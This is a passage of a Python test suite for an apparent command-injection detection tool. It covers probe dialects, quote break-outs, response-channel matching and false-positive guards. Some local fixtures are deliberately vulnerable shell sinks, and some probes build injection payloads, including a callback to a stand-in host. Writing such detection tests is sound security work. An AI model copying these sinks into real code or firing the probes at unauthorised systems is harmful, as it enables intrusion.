
    def test_explicit_separators_still_win_outright(self):
        method = ReflectedMath(self.gen, {"sink_shapes": ("chain",), "separators": ["; "]})
        self.assertEqual(method._separators("unix"), ("; ",))

    def test_windows_rungs_map_to_cmd_vocabulary(self):
        # ';' is not a cmd.exe separator, so a rung name must resolve against
        # the environment's own table rather than a global one.
        method = ReflectedMath(self.gen, {"sink_shapes": ("sep",)})
        self.assertEqual(method._separators("windows"), (" & ",))
        method = ReflectedMath(self.gen, {"sink_shapes": ("newline",)})
        self.assertEqual(method._separators("windows"), ())

    def test_auto_is_unchanged_for_the_separator_sweep(self):
        self.assertEqual(ReflectedMath(self.gen)._separators("unix"),
                         ReflectedMath.DEFAULT_SEPARATORS["unix"])

    # -- end to end ----------------------------------------------------------

    def test_a_quote_filtered_double_quoted_sink_needs_the_substitution_rung(self):
        # The acceptance case. The sink puts the value inside double quotes and
        # strips the quote character, so the dq break-out cannot close it. The
        # file method's core is a redirect, which is inert inside those quotes —
        # a command substitution is the only shape that reaches it.
        import os
        import tempfile

        webroot = shell_writable_dir()

        def route(method, path, params, headers, body):
            if path.startswith("/files/"):
                served = os.path.join(webroot, os.path.basename(path))
                if os.path.exists(served):
                    with open(served) as handle:
                        return 200, handle.read()
                return 404, "not found"
            raw = params.get("host", "").replace('"', "")
            pipe = sh_popen('echo PING "%s" 2>&1' % raw)
            out = pipe.read()
            pipe.close()
            return 200, out

        with local_target(route) as base:
            config = {"webroot": webroot, "web_base_url": f"{base}/files"}
            without = self.gen.run_detection(
                [self.rec], url=f"{base}/?host=FUZZ", methods=["file"],
                config=dict(config, sink_shapes=("sep", "chain", "newline", "sq", "dq", "raw")),
                timeout=15)
            with_ladder = self.gen.run_detection(
                [self.rec], url=f"{base}/?host=FUZZ", methods=["file"],
                config=config, timeout=15)

        self.assertFalse([r for r in without if r["verdict"] == "executed"],
                         "precondition: without the substitution rung this sink reads clean")
        confirmed = [r for r in with_ladder if r["verdict"] == "executed"]
        self.assertTrue(confirmed, "the substitution rung must reach a quote-filtered sink")
        self.assertTrue({r["context"] for r in confirmed} <= rcekit.SUBSTITUTION_CONTEXTS)

    def test_a_clean_target_stays_negative_through_every_rung(self):
        # Widening the ladder must not widen what gets confirmed.
        with local_target(lambda *a: (200, "<html>static 12345678</html>")) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/?host=FUZZ", methods=["reflected"])
        self.assertFalse([r for r in results if r["verdict"] == "executed"])


# Characters a conforming JSON encoder is allowed to emit as an escape that
# `_encoded_search` does not undo. `/` is the one that bit: it is a legal
# JSON escape and an illegal Python one, so `unicode_escape` leaves `\/`
# alone and the raw body never matches.
HARD_TO_PEEL = frozenset('"' + chr(92) + '/')


class ResponseChannelTestCase(unittest.TestCase):
    """The computed value is looked for in every channel of the response, not the
    body alone.

    A sink whose output lands in a debug header, a Set-Cookie, a redirect target,
    an HTTP reason phrase or a leaf of a JSON error envelope is a genuinely
    vulnerable target that the body-only matcher reported as `negative`. These
    lock in that the sweep finds it, that the control differential still governs
    the verdict, and that widening the search did not open a false-positive path
    through numeric transport headers."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")
        self.method = ReflectedMath(self.gen)

    def _probe(self, seed=11):
        import random as _random
        return self.method.build_probes(self.rec, _random.Random(seed))[0]

    # -- channel construction ------------------------------------------------

    def test_body_is_always_the_first_channel(self):
        # Order matters for the evidence line: the common case must keep naming
        # no channel at all, which only holds if the body is searched first.
        channels = self.gen._response_channels([("X-Debug", "v")], "hello")
        self.assertEqual(channels[0], ("response body", "hello"))

    def test_application_headers_and_cookie_values_become_channels(self):
        channels = dict(self.gen._response_channels(
            [("X-Debug-Result", "42"), ("Set-Cookie", "last=99; Path=/; HttpOnly")], ""))
        self.assertEqual(channels["header X-Debug-Result"], "42")
        self.assertEqual(channels["header Set-Cookie"], "last=99; Path=/; HttpOnly")
        # The cookie's value is also exposed on its own, so evidence can name the
        # cookie rather than the whole Set-Cookie line.
        self.assertEqual(channels["cookie last"], "99")

    def test_transport_headers_are_excluded(self):
        # Content-Length and friends are generated by the transport layer, never
        # by the application. Searching them would let a bare arithmetic result
        # collide with a byte count and confirm an execution that never happened.
        channels = dict(self.gen._response_channels(
            [("Content-Length", "417"), ("Date", "Mon, 1 Jan 2035 00:00:00 GMT"),
             ("ETag", "12345"), ("Server", "nginx")], ""))
        for absent in ("header Content-Length", "header Date", "header ETag"):
            self.assertNotIn(absent, channels)
        self.assertIn("header Server", channels)

    def test_reason_phrase_and_redirect_target_become_channels(self):
        channels = dict(self.gen._response_channels(
            [], "", reason="Internal Server Error",
            final_url="http://t/landed?x=1", requested_url="http://t/start"))
        self.assertEqual(channels["reason phrase"], "Internal Server Error")
        self.assertEqual(channels["redirect target"], "http://t/landed?x=1")

    def test_redirect_channel_is_absent_when_no_redirect_happened(self):
        channels = dict(self.gen._response_channels(
            [], "", final_url="http://t/same", requested_url="http://t/same"))
        self.assertNotIn("redirect target", channels)

    def test_json_leaves_are_addressed_by_path(self):
        body = json.dumps({"error": {"detail": "cannot render 2058898001"},
                           "items": [{"v": 7}], "ok": False, "none": None})
        channels = dict(self.gen._json_leaf_channels(body))
        self.assertEqual(channels["JSON field error.detail"], "cannot render 2058898001")
        self.assertEqual(channels["JSON field items[0].v"], "7")
        # Booleans and nulls carry no computed value, so they are not channels.
        self.assertNotIn("JSON field ok", channels)
        self.assertNotIn("JSON field none", channels)

    def test_json_leaf_channel_decodes_escaped_values(self):
        # A value the encoder escaped is invisible to a substring search of the
        # serialised body; parsing first is what makes it findable.
        body = r'{"msg": "id=20\u0035\u0038"}'
        self.assertNotIn("2058", body)
        self.assertIn(("JSON field msg", "id=2058"), self.gen._json_leaf_channels(body))

    def test_non_json_body_yields_no_leaf_channels(self):
        self.assertEqual(self.gen._json_leaf_channels("<html>not json</html>"), [])

    def test_deeply_nested_json_costs_a_channel_not_the_request(self):
        # json.loads' scanner recurses in C and raises RecursionError on a deeply
        # nested body. Channels are built inside the delivery try/except, so an
        # escaping exception would report a response that arrived perfectly well
        # as a failed request -- letting a target hide a live sink behind a
        # thousand nested arrays. Losing the JSON leaves is the acceptable cost;
        # losing the response is not.
        nesting = deep_json_nesting()
        deep = "[" * nesting + '"x"' + "]" * nesting
        self.assertEqual(self.gen._json_leaf_channels(deep), [])
        channels = self.gen._response_channels([("X-Debug", "v")], deep)
        self.assertEqual(channels[0], ("response body", deep))
        self.assertIn(("header X-Debug", "v"), channels)

    def test_a_recursion_error_from_the_json_parser_costs_only_its_channels(self):
        # The parser's own limit moved between interpreter versions, so the
        # handling is pinned deterministically rather than through whichever
        # nesting depth happens to break the current CPython.
        import unittest.mock as mock
        with mock.patch("rcekit.json.loads", side_effect=RecursionError("too deep")):
            self.assertEqual(self.gen._json_leaf_channels('{"a": 1}'), [])
            channels = self.gen._response_channels([("X-Debug", "v")], '{"a": 1}')
        self.assertEqual(channels[0], ("response body", '{"a": 1}'))
        self.assertIn(("header X-Debug", "v"), channels)

    def test_a_marked_json_response_keeps_its_leaf_channels(self):
        # The response half of the byte-order-mark gap 3.1.2 closed on the
        # request side. `json.loads` rejects the mark outright, so a marked
        # body used to yield no leaves at all; the earlier version of this test
        # pinned that and said in as many words that closing it should be a
        # deliberate act with a failing test in front of it. This is that act.
        bom = rcekit._BOM
        body = '{"out": "RKAAAAA1234RKBBBBB"}'
        leaves = [("JSON field out", "RKAAAAA1234RKBBBBB")]
        self.assertEqual(self.gen._json_leaf_channels(body), leaves)
        self.assertEqual(self.gen._json_leaf_channels(bom + body), leaves,
                         "a mark must not cost the response its leaves")

    def test_a_mark_costs_the_channel_name_for_a_value_peeling_can_reach(self):
        # The common case, and the reason this is usually a loss of precision
        # rather than of coverage: the body channel carries the whole document
        # and _encoded_search peels the escape out of it.
        #
        # The escapes below are built from chr(92) rather than written as
        # literals on purpose. An editor -- or a tool writing this file -- that
        # interprets a backslash-u sequence turns the escaped form into the
        # character itself, and the assertion then passes while testing nothing.
        bs = chr(92)
        bom = rcekit._BOM
        body = '{"msg": "id=20' + bs + 'u0035' + bs + 'u0038"}'
        self.assertNotIn("2058", body)
        for candidate in (body, bom + body):
            channels = self.gen._response_channels(
                [("Content-Type", "application/json")], candidate)
            self.assertEqual(self.method._search_channels("2058", channels),
                             "response body", candidate)

    def test_a_value_only_the_leaf_can_reach_survives_a_mark(self):
        # The case that made the leaf half worth fixing rather than only
        # documenting. JSON's `\/` escape and a surrogate pair are not among the
        # forms _encoded_search peels, so the parsed leaf is the ONLY channel
        # that reaches such a value -- and before 3.7.1 a marked response had no
        # leaves, so it was found on no channel at all. That was a lost
        # confirmation, not a lost label, and this asserts it is recovered.
        #
        # No method was ever exposed to it, because every `expected` value the
        # methods build is tag-bracketed decimal digits and no conforming JSON
        # encoder escapes [A-Za-z0-9] -- asserted over the whole registry in
        # test_no_method_builds_a_non_alphanumeric_expected_value below. That is
        # what made the gap survivable while it stood, not a reason it was fine.
        import warnings
        bs = chr(92)
        bom = rcekit._BOM
        for body, wanted in (
                ('{"p": "RK' + bs + '/1234' + bs + '/ZZ"}', "RK/1234/ZZ"),
                ('{"p": "RK' + bs + 'ud83d' + bs + 'ude00ZZ"}',
                 "RK" + chr(0x1F600) + "ZZ")):
            self.assertNotIn(wanted, body)
            # `\/` is a valid JSON escape and an invalid Python one, so handing
            # this body to _encoded_search's `unicode_escape` peeling warns on
            # 3.14. Harmless -- that decode sits in its own try/except, so the
            # candidate is skipped and the search keeps its other layers -- but
            # it is the test's own data producing it, so it is kept out of the
            # suite's output rather than left as noise for everyone.
            with warnings.catch_warnings():
                warnings.simplefilter("ignore", DeprecationWarning)
                clean = self.gen._response_channels(
                    [("Content-Type", "application/json")], body)
                found_clean = self.method._search_channels(wanted, clean)
                marked = self.gen._response_channels(
                    [("Content-Type", "application/json")], bom + body)
                found_marked = self.method._search_channels(wanted, marked)
            self.assertEqual(found_clean, "JSON field p", body)
            self.assertEqual(found_marked, "JSON field p", body)

    def test_no_method_builds_a_non_alphanumeric_expected_value(self):
        """The reason the leaf-only loss above costs nothing today.

        Every ``expected`` value the methods build is tag-bracketed decimal
        digits or a lowercase token, and no conforming JSON encoder escapes
        ``[A-Za-z0-9]`` -- so none of them can land in the leaf-only case.

        That is a property of the *probes*, not of the channel, so it is
        asserted over the whole registry. An earlier version of this test read
        one probe of ``ReflectedMath`` while the note beside it claimed
        something about every method, which is a guard narrower than its own
        docstring: a change to ``EvalExpr``, to a file or OOB token, or a method
        added later would never have reached it.

        ``time``, ``boolean`` and ``syntax`` are named rather than skipped. None
        searches a value in a response -- one measures a delay, the other two
        compare response *shape* -- so an empty ``expected`` is right for them
        and only for them. A fourth method falling silent here is a change worth
        looking at, not one to absorb."""
        import random as _random
        searches_no_value = {"time", "boolean", "syntax"}
        # Enough configuration that every method is willing to build: `file`
        # and `write` are gated on their paths, the callback methods on a host.
        config = {
            "oob_host": "oob.test", "oob_listener": None,
            "file_write_path": "/var/www/html", "file_read_url": "http://t.example/{name}",
            "write_read_url": "http://t.example/probe.jsp", "probe_depth": "full",
            "argv_binaries": ("auto",),
        }
        checked = 0
        for name, cls in rcekit.DETECTION_METHODS.items():
            method = cls(self.gen, config)
            probes = []
            for environment in ("unix", "windows", "powershell", "java", "php",
                                "nodejs", "dotnet"):
                for context in ("raw", "json", "html", "xml", "yaml"):
                    record = make_record(environment=environment, context=context,
                                         mode="detection", category="detection")
                    if method.applicable(record):
                        probes.extend(method.build_probes(record, _random.Random(7)))
            # A loop that built nothing for a method would report coverage it
            # does not have, which is the failure this whole file is about.
            self.assertTrue(probes, f"{name} built no probes, so it was not checked")
            values = [p.expected for p in probes if p.expected]
            if name in searches_no_value:
                self.assertEqual(values, [], f"{name} is listed as searching no value")
                continue
            self.assertTrue(values, f"{name} built no expected value to check")
            for value in values:
                # `isalnum()` stood here and was a *proxy*: it answered the
                # right way for every expected value that existed when it was
                # written, and `include` broke it without breaking the property
                # it stands for -- its signatures carry a space and a colon,
                # which no JSON encoder escapes. So the property is tested
                # directly now: no character an encoder may turn into an escape
                # the raw-body search cannot peel. That still catches both cases
                # the leaf-only test measured -- a `/` and an astral character.
                risky = sorted({c for c in value
                                if c in HARD_TO_PEEL or not c.isprintable()
                                or not c.isascii()})
                self.assertEqual(
                    risky, [],
                    f"{name} builds expected={value!r}, carrying {risky} -- a "
                    "JSON encoder may escape those into a form the encoded-value "
                    "search cannot peel, so the value would be reachable only "
                    "through a parsed leaf; see the leaf-only test above")
                checked += 1
        self.assertGreater(checked, 500, "the sweep should cover the whole registry")

    def test_a_marked_json_response_takes_the_structural_shape_reading(self):
        # The other half, and it had to move with the first: these are two
        # readings of the same body, and stripping the mark in one and not the
        # other makes them disagree about what a response *is* -- the shape of
        # the request-side bug 3.1.2 fixed, reached from the other direction.
        #
        # This function is `boolean`'s oracle input, which is why it waited for
        # the mongo-express bench case: changing what a detection method reads
        # is not settleable on a fixture. The direction is toward fewer false
        # positives, not more. The structural reading drops every scalar, so a
        # request id or a timestamp cannot make two identical answers differ;
        # the word-count fallback a marked body used to get cannot.
        bom = rcekit._BOM
        body = '{"rows": [{"a": 1}, {"a": 2}]}'
        self.assertEqual(rcekit.response_shape(200, body)[:2], ("json", 200))
        self.assertEqual(rcekit.response_shape(200, bom + body)[:2], ("json", 200))
        # And the two readings now agree, which is the property that matters
        # more than either of them alone.
        self.assertEqual(rcekit.response_shape(200, bom + body),
                         rcekit.response_shape(200, body))

    def test_a_marked_body_that_is_not_json_still_takes_the_text_reading(self):
        # The near neighbour. Stripping the mark must not make the shape reader
        # credulous about what it is looking at: a body that is still not JSON
        # once the mark is gone goes down exactly the path it did before.
        bom = rcekit._BOM
        for body in ("plain words here", "<html><p>x</p></html>"):
            self.assertEqual(rcekit.response_shape(200, bom + body)[:2],
                             rcekit.response_shape(200, body)[:2], body)
        self.assertEqual(rcekit.response_shape(200, bom + "plain words")[0], "text")
        self.assertEqual(rcekit.response_shape(200, bom + "<a><b/></a>")[0], "markup")

    def test_leaf_walk_is_bounded_by_depth_and_count(self):
        nested = json.dumps({"a": {"b": {"c": "deep"}}})
        self.assertEqual(self.gen._json_leaf_channels(nested, max_depth=1), [])
        self.assertTrue(self.gen._json_leaf_channels(nested, max_depth=8))
        wide = json.dumps({"k%d" % i: i for i in range(50)})
        self.assertEqual(len(self.gen._json_leaf_channels(wide, limit=10)), 10)

    def test_channel_construction_never_turns_a_response_into_an_error(self):
        # Belt and braces for the same failure mode: whatever goes wrong while
        # building channels, a delivered response keeps its body channel.
        class Hostile:
            reason = "OK"
            url = "http://t/x"

            @property
            def headers(self):
                raise RuntimeError("boom")

        self.assertEqual(self.gen._channels_from_response(Hostile(), "hello", "http://t/x")[0],
                         ("response body", "hello"))

    # -- verdicts ------------------------------------------------------------

    def test_confirms_a_value_carried_only_by_a_header(self):
        probe = self._probe()
        obs = Observation(200, "nothing here", control_body="idle",
                          channels=[("response body", "nothing here"),
                                    ("header X-Debug-Result", f"out={probe.expected}")],
                          control_channels=[("response body", "idle")])
        verdict = self.method.confirm(obs, probe)
        self.assertEqual(verdict.status, "executed")
        # Reproducible by hand: the evidence must say where to look.
        self.assertIn("header X-Debug-Result", verdict.evidence)

    def test_body_match_evidence_is_unchanged(self):
        # Widening the search must not change what a body-carried confirmation
        # reads like in a report.
        probe = self._probe()
        verdict = self.method.confirm(
            Observation(200, f"out {probe.expected}", control_body="idle"), probe)
        self.assertEqual(verdict.status, "executed")
        self.assertNotIn(" in ", verdict.evidence.split("(")[0])

    def test_confirms_a_value_nested_in_a_json_error_envelope(self):
        import random as _random
        probe = EvalExpr(self.gen).build_probes(self.rec, _random.Random(3))[0]
        body = json.dumps({"error": {"detail": f"evaluated to {probe.expected}"}})
        channels = ([("response body", body)]
                    + self.gen._json_leaf_channels(body))
        verdict = EvalExpr(self.gen).confirm(
            Observation(500, body, control_body="{}", channels=channels,
                        control_channels=[("response body", "{}")]), probe)
        self.assertEqual(verdict.status, "executed")

    def test_control_carrying_the_value_in_any_channel_blocks_confirmation(self):
        # Invariant: `executed` requires the value to be absent from the
        # payload-free control. A control that already carries it means the value
        # is not attributable to execution, wherever it surfaced.
        probe = self._probe()
        obs = Observation(200, "nothing", control_body="idle",
                          channels=[("response body", "nothing"),
                                    ("header X-Echo", probe.expected)],
                          control_channels=[("response body", "idle"),
                                            ("header X-Echo", probe.expected)])
        verdict = self.method.confirm(obs, probe)
        self.assertEqual(verdict.status, "inconclusive")
        self.assertIn("header X-Echo", verdict.evidence)

    def test_value_absent_from_every_channel_stays_negative(self):
        probe = self._probe()
        obs = Observation(200, "nothing", control_body="idle",
                          channels=[("response body", "nothing"),
                                    ("header X-Debug", "unrelated")],
                          control_channels=[("response body", "idle")])
        self.assertEqual(self.method.confirm(obs, probe).status, "negative")

    def test_a_numeric_transport_header_cannot_confirm(self):
        # A boundary-fenced expected value is a bare number, and Content-Length
        # is a bare number too. Excluding transport headers is what keeps that
        # collision from reading as execution.
        #
        # The probe is built here rather than found among `reflected`'s, which
        # no longer ships one: `EvalExpr` still matches a bare product
        # boundary-fenced, so the collision this test exists for is live and
        # the shape of probe that meets it has to come from somewhere.
        probe = Probe(payload="whatever", expected="937744", boundary=True)
        channels = self.gen._response_channels(
            [("Content-Length", probe.expected)], "nothing here")
        verdict = self.method.confirm(
            Observation(200, "nothing here", control_body="idle", channels=channels,
                        control_channels=[("response body", "idle")]), probe)
        self.assertEqual(verdict.status, "negative")

    def test_channels_default_to_the_body_when_absent(self):
        # An Observation built from a body alone must behave exactly as it did
        # before channels existed.
        probe = self._probe()
        self.assertEqual(
            self.method.confirm(
                Observation(200, f"x {probe.expected} y", control_body="idle"), probe).status,
            "executed")

    def test_file_method_control_differential_covers_every_channel(self):
        import random as _random
        fb = FileBased(self.gen, {"webroot": "/var/www", "web_base_url": "http://t"})
        probe = fb.build_probes(self.rec, _random.Random(4))[0]
        obs = Observation(200, "ok", followup_body=probe.expected,
                          control_channels=[("response body", "idle"),
                                            ("header X-Echo", probe.expected)])
        self.assertEqual(fb.confirm(obs, probe).status, "inconclusive")

    # -- end to end ----------------------------------------------------------

    def test_header_only_sink_confirms_end_to_end(self):
        # The whole point, against a real socket: a sink that puts command output
        # in a response header and nothing in the body used to report `negative`.
        import os

        def route(method, path, params, headers, body):
            pipe = sh_popen("echo " + params.get("host", "") + " 2>&1")
            out = pipe.read()
            pipe.close()
            return 200, "<html>no output here</html>", [("X-Cmd-Out", out.replace("\n", " "))]

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/hdr?host=FUZZ", methods=["reflected"])
        confirmed = [r for r in results if r["verdict"] == "executed"]
        self.assertTrue(confirmed, "a header-only sink must confirm")
        self.assertTrue(any("header X-Cmd-Out" in r["detail"] for r in confirmed))

    def test_non_2xx_body_still_confirms_end_to_end(self):
        # Many evaluators surface the computed value only in a 500 stack trace.
        # An early exit on status would suppress that whole class silently.
        import os

        def route(method, path, params, headers, body):
            pipe = sh_popen("echo " + params.get("host", "") + " 2>&1")
            out = pipe.read()
            pipe.close()
            return 500, "Traceback: rendering failed\n" + out

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/err?host=FUZZ", methods=["reflected"])
        self.assertTrue([r for r in results if r["verdict"] == "executed"],
                        "a 500 response carrying the computed value must confirm")

    def test_deeply_nested_json_does_not_silence_detection_end_to_end(self):
        # The evasion this guards against: a target that buries its response in
        # deep JSON would make every probe report `error` -- "never reached the
        # target" -- and a live sink would read as untestable.
        import os

        nesting = deep_json_nesting()

        def route(method, path, params, headers, body):
            pipe = sh_popen("echo " + params.get("host", "") + " 2>&1")
            out = pipe.read()
            pipe.close()
            return 200, "[" * nesting + json.dumps(out) + "]" * nesting

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/deep?host=FUZZ", methods=["reflected"])
        self.assertFalse([r for r in results if r["verdict"] == "error"],
                         "a delivered response must never be reported as a delivery failure")
        self.assertTrue([r for r in results if r["verdict"] == "executed"],
                        "the body channel still carries the computed value")

    def test_a_clean_target_stays_negative_across_all_channels(self):
        # False-positive resistance, restated for the wider sweep: a target that
        # never executes anything must not confirm through any channel.
        def route(method, path, params, headers, body):
            return 200, "<html>static page 12345678</html>", [
                ("X-Request-Id", "abc-123"), ("Set-Cookie", "sid=deadbeef; Path=/")]

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/safe?host=FUZZ", methods=["reflected", "eval"])
        self.assertFalse([r for r in results if r["verdict"] == "executed"],
                         "a non-executing target must not confirm through any channel")


class SinkEnvDialectTestCase(unittest.TestCase):
    """The sink shell: which dialect a probe is written in.

    `$((a+b))`, `sleep` and `$(echo TAG)` are POSIX constructs. On cmd.exe or
    PowerShell they are inert literal text, so a probe written in the wrong
    dialect costs a request and can only ever come back negative. The dialect
    was previously inferred from the corpus environment alone, which put every
    `windows` carrier -- including the one whose context is literally named
    `powershell` -- on the cmd.exe core.

    The PowerShell shapes asserted here were each validated against pwsh 7.4
    before being written down; the tests pin the shapes, not the shell."""

    def setUp(self):
        self.gen = RCEKit()

    # -- which dialect a carrier gets ----------------------------------------

    def test_the_dialect_follows_the_carrier(self):
        cases = [
            (dict(environment="unix", context="raw"), "unix"),
            (dict(environment="php", context="raw"), "unix"),
            (dict(environment="windows", context="raw"), "windows"),
            (dict(environment="windows", context="windows_cmd"), "windows"),
            (dict(environment="windows", context="unix_shell"), "windows"),
            (dict(environment="windows", context="powershell"), "powershell"),
            (dict(environment="dotnet", context="powershell"), "powershell"),
            (dict(environment="dotnet", context="windows_cmd"), "windows"),
            (dict(environment="dotnet", context="raw"), "unix"),
        ]
        for overrides, expected in cases:
            with self.subTest(**overrides):
                self.assertEqual(
                    rcekit.sink_env_for(make_record(**overrides), {}), expected)

    def test_a_powershell_carriers_breakouts_stay_powershell(self):
        # The quote and substitution carriers are built by replacing the
        # context, so re-deriving the dialect from the environment alone would
        # hand a PowerShell carrier's break-outs to cmd.exe. That is the defect
        # this ordering exists to prevent, so it is pinned rather than implied.
        for context in ("shell_single_quoted", "shell_double_quoted", "shell_subshell"):
            with self.subTest(context=context):
                record = make_record(environment="windows", context=context)
                self.assertEqual(rcekit.sink_env_for(record, {}), "powershell")

    def test_an_explicit_dialect_wins_over_every_inference(self):
        # The corpus environment names the application runtime, not the OS: a
        # PHP application on IIS is a case only the operator can see.
        record = make_record(environment="php", context="raw")
        self.assertEqual(rcekit.sink_env_for(record, {"sink_env": "windows"}), "windows")
        windows = make_record(environment="windows", context="powershell")
        self.assertEqual(rcekit.sink_env_for(windows, {"sink_env": "unix"}), "unix")

    def test_parse_sink_env_refuses_a_typo(self):
        self.assertIsNone(rcekit.parse_sink_env(None))
        self.assertIsNone(rcekit.parse_sink_env("auto"))
        self.assertEqual(rcekit.parse_sink_env(" PowerShell "), "powershell")
        with self.assertRaises(ValueError) as caught:
            rcekit.parse_sink_env("win32")
        # Silently falling back to POSIX is the one outcome an operator who
        # reached for this flag is trying to avoid.
        self.assertIn("win32", str(caught.exception))

    # -- the cores -----------------------------------------------------------

    def _probes(self, method, record, config=None):
        import random as _random
        return method(self.gen, config or {}).build_probes(record, _random.Random(3))

    def test_a_powershell_carrier_no_longer_gets_the_cmd_core(self):
        record = make_record(environment="windows", context="powershell")
        payloads = [p.payload for p in self._probes(ReflectedMath, record)]
        self.assertTrue(payloads)
        for payload in payloads:
            self.assertNotIn("set /a", payload, "cmd.exe arithmetic on a PowerShell sink")
            self.assertNotIn("for /f", payload)

    def test_the_powershell_core_computes_a_product_locally(self):
        record = make_record(environment="windows", context="powershell")
        probes = self._probes(ReflectedMath, record)
        self.assertTrue(probes)
        for probe in probes:
            operands = re.search(r"\$\((\d+)\*(\d+)\)", probe.payload)
            self.assertIsNotNone(operands, probe.payload)
            product = int(operands.group(1)) * int(operands.group(2))
            # Reflection returns the literal `$(a*b)`, never the product.
            self.assertIn(str(product), probe.expected)
            self.assertEqual(probe.forbidden, operands.group(0))

    def test_the_canonical_powershell_core_carries_no_quote(self):
        # An unquoted PowerShell argument is an expandable string, so the core
        # needs no quote -- which is what lets the quote-wrapping contexts carry
        # it at all (see _context_swallows).
        record = make_record(environment="windows", context="powershell")
        probes = self._probes(ReflectedMath, record, {"probe_depth": "quick"})
        self.assertTrue(probes)
        for probe in probes:
            self.assertNotIn('"', probe.payload)
            self.assertNotIn("'", probe.payload)

    def test_powershell_writes_with_set_content_not_a_redirect(self):
        # `>` is Out-File, whose default encoding on Windows PowerShell 5.1 is
        # UTF-16LE: the write would land and the read-back would still not find
        # the token, so the probe would report negative on a target it owned.
        record = make_record(environment="windows", context="powershell")
        config = {"file_write_path": "C:\\inetpub\\wwwroot",
                  "file_read_url": "http://t/{name}"}
        probes = self._probes(FileBased, record, config)
        self.assertTrue(probes)
        for probe in probes:
            self.assertIn("Set-Content -Path C:\\inetpub\\wwwroot\\rcekit-", probe.payload)
            self.assertNotIn(">", probe.payload)
            self.assertTrue(probe.followup["cleanup"].startswith("Remove-Item -Force "))

    def test_powershell_sleeps_in_milliseconds(self):
        method = ParametricTime(self.gen, {})
        # -Seconds takes an integer, so a fractional --time-base would collapse
        # two of the regression's three levels onto each other.
        self.assertEqual(method._sleep_core(2.5, "powershell"),
                         "Start-Sleep -Milliseconds 2500")
        self.assertEqual(method._sleep_core(0.0, "powershell"),
                         "Start-Sleep -Milliseconds 0")
        self.assertEqual(method._sleep_core(2.0, "unix"), "sleep 2")

    def test_powershell_calls_back_without_a_nested_shell(self):
        record = make_record(environment="windows", context="powershell")
        probes = self._probes(rcekit.OobCallback, record,
                              {"oob_host": "oob.example", "probe_depth": "quick"})
        payloads = [p.payload for p in probes]
        self.assertTrue(any("iwr -useb http://" in p for p in payloads), payloads)
        # The cmd.exe shape reaches PowerShell through `powershell -c "..."`,
        # and those double quotes are what stop a quoted context carrying it.
        self.assertFalse([p for p in payloads if "powershell -c" in p])

    def test_the_unix_cores_are_unchanged(self):
        # Backward compatibility: the dialect split must not move the shape that
        # every existing target is confirmed by.
        record = make_record(environment="unix", context="raw")
        payloads = [p.payload for p in self._probes(ReflectedMath, record)]
        self.assertTrue(any("$((" in p for p in payloads), payloads)
        self.assertEqual(ParametricTime(self.gen, {})._sleep_core(2.0), "sleep 2")

    # -- separators and carriers ---------------------------------------------

    def test_powershell_has_no_pipe_break_out(self):
        # Measured: `cmd | Start-Sleep -Milliseconds 500` is a parameter-binding
        # error, not a fresh command with stdin attached, and it fails that way
        # for every cmdlet these probes use.
        separators = ReflectedMath(self.gen)._separators("powershell")
        self.assertNotIn("| ", separators)
        self.assertEqual(separators[0], "; ")
        self.assertIn("\n", separators)

    def test_the_chain_rung_resolves_per_dialect(self):
        method = ReflectedMath(self.gen, {"sink_shapes": ("chain",)})
        self.assertEqual(method._separators("powershell"), ("&& ", "|| "))
        self.assertEqual(method._separators("windows"), (" | ", " || ", " && "))
        self.assertEqual(method._separators("unix"), ("| ", "|| ", "&& "))

    def _contexts(self, environment, config=None):
        records = [make_record(environment=environment, context="raw")]
        carriers = self.gen._detection_carriers(iter(records), config or {})
        return sorted(c.context for c in carriers)

    def test_cmd_gets_no_quote_or_substitution_carriers(self):
        # cmd.exe has no comment character and no command substitution, so all
        # three rungs were previously built for it as payloads it cannot run.
        self.assertEqual(self._contexts("windows"), ["raw"])

    def test_powershell_gets_the_quote_rungs_but_not_the_backtick(self):
        # In PowerShell the backtick is the escape character, not a
        # substitution, so that context is inert there.
        contexts = self._contexts("unix", {"sink_env": "powershell"})
        self.assertIn("shell_subshell", contexts)
        self.assertIn("shell_single_quoted", contexts)
        self.assertNotIn("shell_backtick", contexts)

    def test_unix_keeps_both_substitution_forms(self):
        contexts = self._contexts("unix")
        self.assertIn("shell_subshell", contexts)
        self.assertIn("shell_backtick", contexts)

    def test_dotnet_also_gets_the_windows_dialect_carriers(self):
        # The one runtime whose corpus environment names a platform. Every other
        # runtime keeps the POSIX shape: a language does not say which OS it
        # runs on.
        self.assertEqual(
            [c for c in self._contexts("dotnet") if c in ("windows_cmd", "powershell")],
            ["powershell", "windows_cmd"])
        self.assertIn("raw", self._contexts("dotnet"))
        for runtime in ("java", "python", "php"):
            with self.subTest(runtime=runtime):
                contexts = self._contexts(runtime)
                self.assertNotIn("windows_cmd", contexts)
                self.assertNotIn("powershell", contexts)

    def test_pinning_the_dialect_suppresses_the_extra_carriers(self):
        # The operator has already answered the question the inference exists
        # for, so paying for a second dialect is not this function's call.
        self.assertEqual(self._contexts("dotnet", {"sink_env": "unix"}),
                         ["raw", "shell_backtick", "shell_double_quoted",
                          "shell_single_quoted", "shell_subshell"])

    def test_a_pinned_cmd_dialect_narrows_the_printed_ladder(self):
        # The pre-flight plan is an audit of the traffic about to be sent, so it
        # must not name rungs cmd.exe has no syntax for.
        shapes = rcekit.effective_sink_shapes({"sink_env": "windows"})
        self.assertEqual(shapes, ("sep", "raw", "chain"))
        self.assertEqual(rcekit.effective_sink_shapes({"sink_env": "powershell"}),
                         ("sep", "raw", "chain", "newline", "dq", "sq", "subshell"))

    # -- end to end ----------------------------------------------------------

    def test_a_powershell_only_sink_confirms(self):
        """A sink that understands *only* the PowerShell shape.

        The route stands in for `powershell.exe -Command`: it evaluates the
        subexpression the PowerShell core is built from and echoes anything else
        back verbatim, so a POSIX or cmd.exe probe reaching it can only be
        reflected. That is the whole asymmetry this phase closes -- the
        arithmetic shapes for the other two dialects are inert here, exactly as
        they are on a real Windows host."""
        def route(method, path, params, headers, body):
            raw = params.get("host", "")
            rendered = re.sub(r"\$\((\d+)\*(\d+)\)",
                              lambda m: str(int(m.group(1)) * int(m.group(2))), raw)
            return 200, "PING %s\n" % rendered

